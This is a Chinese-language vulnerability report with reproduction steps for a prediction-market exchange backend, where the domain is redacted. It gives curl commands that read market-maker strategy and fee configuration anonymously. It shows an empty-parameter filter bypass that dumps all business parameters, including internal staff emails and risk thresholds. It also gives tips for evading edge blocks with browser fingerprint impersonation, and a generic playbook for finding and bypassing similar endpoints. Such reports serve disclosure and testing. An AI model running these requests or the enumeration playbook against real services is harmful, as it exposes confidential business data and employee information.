# 交易所预测市场后端：匿名读做市策略 / 风控参数 / 内部员工邮箱

## 一句话
预测市场 Spring 后端的两个 `web` 配置接口完全没有登录态要求，且 `biz/param/byNames` 在
**names 传空**时退化为全量返回 —— 一次拿到做市商参数、taker/maker 费率、国家限制清单、
风控阈值与内部员工邮箱。同前缀的下单/账户/运营接口都强制登录（401），
说明这是「意外放行的配置面」。

## 前置条件
- 零账号、零 Cookie、零 Token，公网可达。
- 执行机挂代理时 `--noproxy '*'` / `requests trust_env=False`。
- 浏览器 UA / curl_cffi chrome 指纹更稳（部分边缘对裸 curl UA 有策略）。

## 复现（两发正证 + 一个绕过对照 + 一个鉴权对照）

```bash
B='https://prediction.<domain>/api/platform/predict'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# ① 做市商/费率配置（匿名 200）
curl -sS --noproxy '*' -A "$UA" "$B/market/web/event/configs"
# 200 {"data":[
#   {"id":<n>,"configType":2x,"content":"{\"shortCycle\":{\"spread\":{\"enabled\":false,\"mode\":\"FIXED\",
#      \"percentage\":\"400\",\"fixedValue\":\"10\"},\"bidDepth\":{...},\"askDepth\":{...},
#      \"oneSideMissing\":{\"enabled\":true},\"quoteStale\":{\"enabled\":true}},\"normal\":{...}}"},
#   {"id":<n>,"configType":2y,"content":"{\"shortCycle\":{\"taker\":\"0.025\",\"maker\":\"0\"},
#      \"normal\":{\"taker\":\"0.015\",\"maker\":\"0\"}}"}
# ],"code":0,"msg":"success"}

# ② names 传空 → 绕过按名过滤，返回全量业务参数
curl -sS --noproxy '*' -A "$UA" "$B/market/web/event/biz/param/byNames?names="
# 200 {"data":[ ... 全量（本例 34 条）...
#   {"id":<n>,"businessType":2,"paramType":6,"content":"xxx@<domain>,yyy@<domain>,zzz@<domain>"},
#   {"id":<n>,"businessType":3,"paramType":7,"content":"400000"} ...],"code":0}

# ③ 绕过证据（阴性对照）：非空 names 只按名精确查 → 空
curl -sS --noproxy '*' -A "$UA" "$B/market/web/event/biz/param/byNames?names=a%27b"
# 200 {"data":[],"code":0,"msg":"success"}
# ← 说明 ② 的空值是过滤绕过，不是该接口默认全量

# ④ 鉴权对照：同前缀交易/运营接口强制登录
curl -sS --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -d '{}' \
  -X POST 'https://prediction.<domain>/api/platform/predict/order-center/web/order/place/limit'
# {"code":401,"msg":"not login"}
```

## 判据速查
| 观察 | 结论 |
|---|---|
| `market/web/event/configs` 匿名 200，data 内有 spread/bidDepth/askDepth/oneSideMissing/quoteStale + taker/maker | 运营策略配置面匿名暴露 |
| `biz/param/byNames?names=` 空值返回全量 N 条，非空返回 `[]` | 空值绕过过滤，属实现缺陷 |
| 全量 data 内出现多个 `@同域` 邮箱 + 金额阈值 | 内部员工邮箱 / 风控参数泄露 |
| 同前缀 order / operate 均 `{"code":401,"msg":"not login"}` | 这两处是"意外放行的配置面"，非整体无鉴权 |

## 失败常见原因
- **401/403**：打错主机或前缀（web 面与 order 面可能不同子域）。
- **data 为空**：前置网关丢弃了空参数，试 `?names=&_=1`，或完全不带 `names` 参数。
- **HTML / 502**：走了平台代理，改 `--noproxy '*'`。
- **边缘 403**：换浏览器 UA，或用 curl_cffi `impersonate="chrome131"`。

## 通用打法
匿名配置类接口最容易被漏：优先枚举 `configs` / `param` / `byNames` / `conf` / `setting` / `dict`
这类命名，再对"必填过滤参数"做三态对照（缺参 / 空值 / 正常值 / 通配），
看是否退化为全量返回。空值与通配（`*`、`%`）是最常见的绕过点。